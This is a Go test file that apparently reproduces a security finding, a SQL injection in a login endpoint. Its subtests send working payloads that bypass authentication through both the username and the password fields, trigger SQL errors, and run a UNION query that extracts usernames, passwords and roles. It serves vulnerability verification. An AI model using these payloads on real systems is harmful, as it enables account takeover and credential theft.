package fnd_b72f64c8

import (
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"testing"

	"exocomp-repro-2/internal/httpx"
)

// TestLoginSQLInjection reproduces fnd_b72f64c8.
//
// Source basis (/app/server.py, handle_login): the query is built by raw string
// interpolation of BOTH parameters:
//
//	"SELECT id, username, role FROM users WHERE username = '{username}' AND password = '{password}'"
//
// and the matching row (username, role) is echoed back to the caller. Proof:
//
//  1. baseline wrong password       -> "Invalid credentials."
//  2. username bypass (OR 1=1 --)   -> "Welcome, admin (admin)"
//  3. password bypass (independent) -> "Welcome, admin (admin)"
//  4. error-based (username=admin') -> HTTP 500 "SQL error: ..."
//  5. UNION extraction of the users table (and ONLY the users table)
func TestLoginSQLInjection(t *testing.T) {
	target := httpx.TargetURL()
	client := httpx.NewClient()
	httpx.RequireReachable(t, client, target)

	rec := &httpx.Recorder{}
	rec.WriteOnCleanup(t, "fnd_b72f64c8_login_sqli_responses.txt")
	loginURL := target + "/login"

	// post sends exactly one POST /login form with the given username/password.
	post := func(title, username, password string) *httpx.Response {
		t.Helper()
		form := url.Values{}
		form.Set("username", username)
		form.Set("password", password)
		resp, err := httpx.Do(client, http.MethodPost, loginURL, form)
		if err != nil {
			t.Fatalf("%s: POST /login failed: %v", title, err)
		}
		desc := "POST /login username=" + strconv.Quote(username) + " password=" + strconv.Quote(password)
		rec.Add(title, desc, resp)
		return resp
	}

	t.Run("1_baseline_wrong_password", func(t *testing.T) {
		resp := post("1) Baseline: wrong password for existing admin user", "admin", "wrongpassword")
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("baseline: want HTTP 200, got %d", resp.StatusCode)
		}
		if !strings.Contains(string(resp.Body), "Invalid credentials.") {
			t.Fatalf("baseline: expected 'Invalid credentials.', got %q", string(resp.Body))
		}
	})

	t.Run("2_auth_bypass_username", func(t *testing.T) {
		resp := post("2) Authentication bypass via username parameter", "' OR '1'='1' --", "x")
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("username bypass: want HTTP 200, got %d", resp.StatusCode)
		}
		if !strings.Contains(string(resp.Body), "Welcome, admin (admin)") {
			t.Fatalf("username bypass: expected 'Welcome, admin (admin)', got %q", string(resp.Body))
		}
	})

	t.Run("3_auth_bypass_password", func(t *testing.T) {
		resp := post("3) Authentication bypass via password parameter (independent injection point)", "alice", "' OR '1'='1")
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("password bypass: want HTTP 200, got %d", resp.StatusCode)
		}
		if !strings.Contains(string(resp.Body), "Welcome, admin (admin)") {
			t.Fatalf("password bypass: expected 'Welcome, admin (admin)', got %q", string(resp.Body))
		}
	})

	t.Run("4_error_based_disclosure", func(t *testing.T) {
		resp := post("4) Error-based confirmation via malformed username", "admin'", "x")
		if resp.StatusCode != http.StatusInternalServerError {
			t.Fatalf("error-based: want HTTP 500, got %d", resp.StatusCode)
		}
		if !strings.Contains(string(resp.Body), "SQL error") {
			t.Fatalf("error-based: expected body to contain 'SQL error', got %q", string(resp.Body))
		}
	})

	t.Run("5_union_extract_users_table", func(t *testing.T) {
		// Extracts ONLY the users table; no other table is queried.
		payload := "' OR 1=0 UNION SELECT 1,(SELECT group_concat(username||':'||password||':'||role) FROM users),'x' --"
		resp := post("5) UNION extraction of the users table (only)", payload, "x")
		body := string(resp.Body)
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("union extract: want HTTP 200, got %d (body %q)", resp.StatusCode, body)
		}
		if !strings.Contains(body, "admin:admin:admin") {
			t.Fatalf("union extract: expected 'admin:admin:admin' in body, got %q", body)
		}
		if !strings.Contains(body, "alice:wonderland:user") {
			t.Fatalf("union extract: expected 'alice:wonderland:user' in body, got %q", body)
		}
		if strings.Contains(body, "sqlite_master") {
			t.Fatalf("union extract: unexpected schema leak in users-only extraction: %q", body)
		}
	})

	rec.AddNote("Source basis: /app/server.py handle_login() builds the SQL with f-string interpolation of both username and password (raw, unescaped) and echoes the matched username/role. Scope: only POST /login was contacted; no other host/port.")
}
